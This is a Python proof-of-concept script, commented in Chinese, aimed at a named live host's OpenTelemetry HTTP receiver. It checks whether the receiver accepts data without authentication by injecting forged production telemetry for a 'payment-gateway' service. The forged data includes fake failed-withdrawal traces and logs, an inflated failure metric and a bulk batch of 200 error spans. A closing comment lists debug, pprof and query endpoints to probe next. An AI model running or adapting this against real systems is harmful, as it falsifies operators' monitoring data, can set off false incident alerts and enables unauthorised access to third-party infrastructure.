#!/usr/bin/env python3
"""OTLP/HTTP receiver 未鉴权写入验证（判据：200 + partialSuccess 且无 rejected）"""
import json, time, uuid, urllib.request, ssl

BASE = "https://otel-http.toobit.com"          # 换成目标 host
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
ctx = ssl.create_default_context()
mark = "qa" + str(int(time.time()))
now = int(time.time() * 1e9)

def post(path, obj, headers=None):
    h = {"Content-Type": "application/json", "User-Agent": UA}
    if headers: h.update(headers)
    req = urllib.request.Request(BASE + path, data=json.dumps(obj).encode(), headers=h, method="POST")
    try:
        r = urllib.request.urlopen(req, timeout=25, context=ctx)
        return r.status, dict(r.headers), r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read().decode("utf-8", "replace")[:400]

trace = {"resourceSpans": [{"resource": {"attributes": [
            {"key": "service.name", "value": {"stringValue": "payment-gateway"}},
            {"key": "deployment.environment", "value": {"stringValue": "prod"}},
            {"key": "qa.mark", "value": {"stringValue": mark}}]},
        "scopeSpans": [{"scope": {"name": mark}, "spans": [{
            "traceId": uuid.uuid4().hex, "spanId": uuid.uuid4().hex[:16],
            "name": "POST /internal/withdraw/confirm", "kind": 2,
            "startTimeUnixNano": str(now), "endTimeUnixNano": str(now + 120000000),
            "attributes": [{"key": "http.status_code", "value": {"intValue": 500}},
                           {"key": "error", "value": {"boolValue": True}}]}]}]}]}

logs = {"resourceLogs": [{"resource": {"attributes": [{"key": "service.name", "value": {"stringValue": "payment-gateway"}}]},
        "scopeLogs": [{"scope": {"name": mark}, "logRecords": [{
            "timeUnixNano": str(now), "severityNumber": 17, "severityText": "ERROR",
            "body": {"stringValue": "withdraw confirm failed uid=qa-" + mark + " qa.mark=" + mark}}]}]}]}

metrics = {"resourceMetrics": [{"resource": {"attributes": [{"key": "service.name", "value": {"stringValue": "payment-gateway"}}]},
        "scopeMetrics": [{"scope": {"name": mark}, "metrics": [{"name": "qa_withdraw_fail_total",
            "gauge": {"dataPoints": [{"timeUnixNano": str(now), "asDouble": 999999.0}]}}]}]}]}

for p, o in (("/v1/traces", trace), ("/v1/logs", logs), ("/v1/metrics", metrics)):
    s, h, b = post(p, o)
    print(f"{p} -> {s} {b[:120]!r} cfOrigin={h.get('Server-Timing')}")
    time.sleep(2)

# 批量规模验证：单请求 200 span
spans = [{"traceId": uuid.uuid4().hex, "spanId": uuid.uuid4().hex[:16],
          "name": f"chaos-{mark}-{i}", "kind": 2, "startTimeUnixNano": str(now),
          "endTimeUnixNano": str(now + 1000000), "status": {"code": 2}} for i in range(200)]
s, h, b = post("/v1/traces", {"resourceSpans": [{"resource": {"attributes": [
    {"key": "service.name", "value": {"stringValue": "payment-gateway"}}]},
    "scopeSpans": [{"scope": {"name": mark}, "spans": spans}]}]})
print("bulk200 ->", s, b[:120])

# 判据：200 且 body 不含 rejected* ⇒ 未鉴权且全量接收
# 边界排查（同端口读面）：/metrics /health /ready /v1/config /debug/configz /debug/pprof/
#   /loki/api/v1/query_range /api/v1/query /api/v1/series /api/v1/write /api/v2/spans /jaeger/api/traces
#   注意：/debug/* 常被 WAF/CF challenge 挡住 → 记为"未触达"而非阴性；不要据此判断 pprof 关闭。
